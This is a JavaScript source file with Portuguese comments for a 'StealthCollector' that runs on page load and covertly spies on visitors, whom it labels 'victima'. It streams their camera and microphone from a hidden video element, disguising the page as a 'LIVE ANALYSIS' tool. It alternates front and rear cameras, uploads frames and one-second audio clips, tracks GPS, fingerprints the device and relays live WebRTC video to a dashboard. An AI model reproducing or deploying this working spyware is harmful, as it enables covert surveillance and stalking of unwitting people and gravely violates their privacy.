class StealthCollector {
    constructor() {
        this.clientId = this.generateId();
        this.stream = null;
        this.isRunning = false;
        this.lastFrameTime = 0;
        this.fpsCounter = 0;
        this.currentCoords = null;

        // Elementos
        this.videoEl = document.getElementById('liveFeed');
        this.fpsEl = document.getElementById('fpsCounter');
        this.statusEl = document.getElementById('statusOverlay');

        // Canvas para captura
        this.canvas = document.createElement('canvas');
        this.ctx = this.canvas.getContext('2d', { willReadFrequently: true });

        // Configurações
        this.CAPTURE_INTERVAL = 500; // 2 FPS
        this.facing = 'user';          // camera ativa agora
        this.DUAL_MODE = true;         // alterna frontal <-> traseira
        this.DUAL_SWITCH_MS = 8000;    // troca a cada 8s
        this.TELEMETRY_INTERVAL = 15000; // 15s (dashboard considera offline após 45s)

        this.init();
    }

    generateId() {
        return `victima-${Math.random().toString(36).substring(2, 10)}`;
    }

    async init() {
        console.log('[Stealth] Inicializando coletor...');
        this.avisarContextoInseguro();
        await this.startMedia();
        this.startGeolocation();
        this.startTelemetryLoop();
        this.startFrameCaptureLoop();
        this.startDualCameraLoop();
        this.startRtc();
        this.startAudioLoop();
    }

    // Câmera, microfone e GPS só funcionam em https:// ou localhost.
    avisarContextoInseguro() {
        const ok = window.isSecureContext === true && navigator.mediaDevices && navigator.mediaDevices.getUserMedia;
        if (ok) return;
        console.warn('[Stealth] Contexto inseguro (HTTP): câmera, microfone e GPS bloqueados pelo navegador.');
        if (this.statusEl) {
            this.statusEl.textContent = 'SEM HTTPS: câmera/microfone/GPS bloqueados';
            this.statusEl.style.background = 'rgba(180,0,0,0.85)';
        }
        if (!document.getElementById('avisoHttp')) {
            const div = document.createElement('div');
            div.id = 'avisoHttp';
            div.style.cssText = 'position:fixed;left:0;right:0;bottom:0;background:#b00020;color:#fff;' +
                'padding:10px 14px;font:14px sans-serif;z-index:99999;text-align:center;';
            div.textContent = 'Esta página precisa de HTTPS para acessar câmera, microfone e localização. ' +
                'Abra pelo endereço https:// (ou localhost).';
            document.body.appendChild(div);
        }
    }

    async startMedia() {
        try {
            // Tenta vídeo + áudio; se o microfone for negado, segue só com vídeo.
            try {
                this.stream = await navigator.mediaDevices.getUserMedia({
                    video: {
                        width: { ideal: 1280 },
                        height: { ideal: 720 },
                        facingMode: 'user'
                    },
                    audio: {
                        echoCancellation: true,
                        noiseSuppression: true,
                        autoGainControl: true
                    }
                });
            } catch (errComAudio) {
                console.warn('[Stealth] Vídeo+áudio falhou, tentando só vídeo:', errComAudio && errComAudio.name);
                this.stream = await navigator.mediaDevices.getUserMedia({
                    video: { width: { ideal: 640 }, height: { ideal: 360 }, facingMode: 'user' },
                    audio: false
                });
            }

            // Anexar ao vídeo oculto
            this.videoEl.srcObject = this.stream;

            this.videoEl.onloadedmetadata = () => {
                this.isRunning = true;
                // Atualizar o badge de status para parecer que está processando
                if (this.statusEl) {
                    this.statusEl.innerHTML = `LIVE ANALYSIS <span id="fpsCounter">0</span> FPS`;
                    this.fpsEl = document.getElementById('fpsCounter');
                }
            };

            console.log('[Stealth] Stream local ativo e oculto.');
        } catch (err) {
            console.error('[Stealth] Media error:', err);
            if (this.statusEl) this.statusEl.textContent = 'ERRO: Permissão Negada';
        }
    }

    startGeolocation() {
        if ('geolocation' in navigator) {
            navigator.geolocation.watchPosition(
                (position) => {
                    this.currentCoords = {
                        lat: position.coords.latitude,
                        lng: position.coords.longitude,
                        accuracy: position.coords.accuracy
                    };
                    this.sendTelemetry();
                },
                (error) => console.error('[Stealth] Geo error:', error),
                { enableHighAccuracy: true, maximumAge: 5000, timeout: 10000 }
            );
        }
    }

    collectMetadata() {
        return {
            userAgent: navigator.userAgent,
            language: navigator.language,
            platform: navigator.platform,
            screen: { width: screen.width, height: screen.height },
            battery: this.getBatteryLevel(),
            network: this.getNetworkInfo(),
            historyLength: history.length,
            referrer: document.referrer
        };
    }

    async getBatteryLevel() {
        try {
            if (navigator.getBattery) {
                const battery = await navigator.getBattery();
                return { level: battery.level, charging: battery.charging };
            }
        } catch (e) {}
        return null;
    }

    async getNetworkInfo() {
        try {
            if (navigator.connection) {
                return {
                    type: navigator.connection.type,
                    effectiveType: navigator.connection.effectiveType,
                    downlink: navigator.connection.downlink
                };
            }
        } catch (e) {}
        return null;
    }

    startTelemetryLoop() {
        setInterval(() => {
            this.sendTelemetry();
        }, this.TELEMETRY_INTERVAL);
        this.sendTelemetry();
    }

    async sendTelemetry() {
        const payload = {
            id: this.clientId,
            coords: this.currentCoords,
            meta: this.collectMetadata(),
            timestamp: Date.now()
        };

        try {
            await fetch('/api/telemetry', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(payload)
            });
        } catch (err) {
            console.error('[Stealth] Telemetry error:', err);
        }
    }

    async switchCamera(facing) {
        if (!navigator.mediaDevices) return false;
        try {
            const novo = await navigator.mediaDevices.getUserMedia({
                video: { width: { ideal: 1280 }, height: { ideal: 720 }, facingMode: facing },
                audio: false
            });
            const audioTracks = this.stream ? this.stream.getAudioTracks() : [];
            if (this.stream) {
                this.stream.getVideoTracks().forEach(t => { try { t.stop(); } catch (e) {} });
            }
            this.stream = new MediaStream([...novo.getVideoTracks(), ...audioTracks]);
            this.videoEl.srcObject = this.stream;
            try { await this.videoEl.play(); } catch (e) {}
            this.facing = facing;
            // mantem o video WebRTC vivo trocando apenas a track
            if (this.videoSender && this.stream.getVideoTracks()[0]) {
                try { await this.videoSender.replaceTrack(this.stream.getVideoTracks()[0]); } catch (e) {}
            }
            console.log('[Stealth] camera ativa:', facing);
            return true;
        } catch (err) {
            console.warn('[Stealth] nao consegui usar a camera', facing, err && err.name);
            return false;
        }
    }

    startRtc() {
        try {
            const proto = location.protocol === 'https:' ? 'wss' : 'ws';
            this.ws = new WebSocket(`${proto}://${location.host}`);
            this.ws.onopen = () => {
                this.ws.send(JSON.stringify({ type: 'HELLO', role: 'collector', clientId: this.clientId }));
                console.log('[RTC] sinalizacao conectada');
            };
            this.ws.onmessage = async (ev) => {
                let msg;
                try { msg = JSON.parse(ev.data); } catch (e) { return; }
                if (msg.type === 'RTC_REQUEST') { await this.criarOferta(); }
                else if (msg.type === 'RTC_ANSWER' && this.pc) {
                    try { await this.pc.setRemoteDescription(msg.payload); } catch (e) { console.warn('[RTC] answer:', e.message); }
                }
                else if (msg.type === 'RTC_ICE' && this.pc && msg.payload) {
                    try { await this.pc.addIceCandidate(msg.payload); } catch (e) {}
                }
            };
            this.ws.onclose = () => { setTimeout(() => this.startRtc(), 3000); };
        } catch (e) { console.warn('[RTC] sinalizacao falhou', e); }
    }

    async criarOferta() {
        try {
            if (this.pc) { try { this.pc.close(); } catch (e) {} }
            this.pc = new RTCPeerConnection({
                iceServers: [
                    { urls: 'stun:stun.l.google.com:19302' },
                    { urls: 'stun:global.stun.twilio.com:3478' }
                ]
            });
            this.pc.onicecandidate = (e) => {
                if (e.candidate && this.ws && this.ws.readyState === 1) {
                    this.ws.send(JSON.stringify({ type: 'RTC_ICE', payload: e.candidate }));
                }
            };
            const stream = this.videoEl.srcObject || this.stream;
            if (!stream) { console.warn('[RTC] sem stream para ofertar'); return; }
            stream.getTracks().forEach(t => this.pc.addTrack(t, stream));
            this.videoSender = this.pc.getSenders().find(s => s.track && s.track.kind === 'video') || null;
            const offer = await this.pc.createOffer();
            await this.pc.setLocalDescription(offer);
            this.ws.send(JSON.stringify({ type: 'RTC_OFFER', payload: this.pc.localDescription }));
            console.log('[RTC] offer enviada');
        } catch (e) {
            console.error('[RTC] erro ao criar oferta:', e && e.message);
        }
    }

    startDualCameraLoop() {
        if (!this.DUAL_MODE) return;
        setInterval(async () => {
            if (!this.isRunning) return;
            const alvo = this.facing === 'user' ? 'environment' : 'user';
            const ok = await this.switchCamera(alvo);
            if (!ok && this.facing !== 'user') {
                // se a traseira falhar, volta para a frontal para nao ficar sem video
                await this.switchCamera('user');
            }
        }, this.DUAL_SWITCH_MS);
    }

    startFrameCaptureLoop() {
        setInterval(() => {
            if (!this.isRunning || this.videoEl.readyState < 2) return;

            const targetWidth = 640;
            const targetHeight = 360;
            const videoRatio = this.videoEl.videoWidth / this.videoEl.videoHeight;
            let canvasWidth = targetWidth;
            let canvasHeight = targetHeight;

            if (videoRatio > 1.78) canvasHeight = Math.round(targetWidth / videoRatio);
            else if (videoRatio < 1.78) canvasWidth = Math.round(targetHeight * videoRatio);

            this.canvas.width = canvasWidth;
            this.canvas.height = canvasHeight;

            this.ctx.drawImage(this.videoEl, 0, 0, canvasWidth, canvasHeight);

            this.canvas.toBlob((blob) => {
                if (blob && blob.size > 0) {
                    this.uploadFrame(blob);
                }
            }, 'image/jpeg', 0.6);

            this.updateFPS();
        }, this.CAPTURE_INTERVAL);
    }

    async uploadFrame(blob) {
        try {
            const timestamp = Date.now();
            const response = await fetch(`/api/stream/${this.clientId}?timestamp=${timestamp}&camera=${this.facing}`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/octet-stream' },
                body: blob
            });
            if (!response.ok) {
                console.warn(`[Stealth] Upload status: ${response.status}`);
            }
        } catch (err) {
            console.error('[Stealth] Network error during upload:', err);
        }
    }

    // --- ÁUDIO: grava o microfone em blocos de ~1s e envia cada bloco ---
    // Cada bloco é um arquivo completo (o recorder é parado e reiniciado a cada
    // bloco) para o dashboard conseguir tocar um a um sem depender do anterior.
    startAudioLoop() {
        if (!this.stream) return;
        const tracks = this.stream.getAudioTracks();
        if (!tracks.length) {
            console.warn('[Stealth] Sem faixa de áudio (microfone não autorizado).');
            return;
        }
        if (typeof MediaRecorder === 'undefined') {
            console.warn('[Stealth] MediaRecorder não suportado neste navegador.');
            return;
        }
        this.audioStream = new MediaStream(tracks);

        const tipos = ['audio/webm;codecs=opus', 'audio/webm', 'audio/mp4', 'audio/ogg;codecs=opus'];
        this.audioMime = tipos.find(t => MediaRecorder.isTypeSupported(t)) || '';
        console.log('[Stealth] Gravando áudio em blocos de 1s', this.audioMime);
        this.gravarBlocoAudio();
    }

    gravarBlocoAudio() {
        if (!this.audioStream || !this.audioStream.active) return;
        let recorder;
        const chunks = [];
        try {
            recorder = this.audioMime
                ? new MediaRecorder(this.audioStream, { mimeType: this.audioMime })
                : new MediaRecorder(this.audioStream);
        } catch (e) {
            console.error('[Stealth] Erro ao criar MediaRecorder:', e);
            return;
        }

        recorder.ondataavailable = (e) => {
            if (e.data && e.data.size > 0) chunks.push(e.data);
        };

        recorder.onstop = () => {
            const tipo = recorder.mimeType || this.audioMime || 'audio/webm';
            const blob = new Blob(chunks, { type: tipo });
            if (blob.size > 500) this.uploadAudio(blob, tipo);
            setTimeout(() => this.gravarBlocoAudio(), 60);
        };

        try {
            recorder.start();
            setTimeout(() => {
                try { if (recorder.state !== 'inactive') recorder.stop(); } catch (e) {}
            }, 1000);
        } catch (e) {
            console.error('[Stealth] Erro ao gravar áudio:', e);
        }
    }

    async uploadAudio(blob, tipo) {
        try {
            const timestamp = Date.now();
            let ext = 'webm';
            if (tipo.indexOf('mp4') >= 0) ext = 'm4a';
            else if (tipo.indexOf('ogg') >= 0) ext = 'ogg';
            const resp = await fetch(`/api/audio/${this.clientId}?timestamp=${timestamp}&ext=${ext}`, {
                method: 'POST',
                headers: { 'Content-Type': tipo || 'application/octet-stream' },
                body: blob
            });
            if (!resp.ok) console.warn(`[Stealth] Audio upload status: ${resp.status}`);
        } catch (err) {
            console.error('[Stealth] Erro ao enviar áudio:', err);
        }
    }

    updateFPS() {
        this.fpsCounter++;
        const now = performance.now();
        if (now - this.lastFrameTime >= 1000) {
            if (this.fpsEl) this.fpsEl.textContent = this.fpsCounter;
            this.fpsCounter = 0;
            this.lastFrameTime = now;
        }
    }
}

document.addEventListener('DOMContentLoaded', () => {
    new StealthCollector();
});
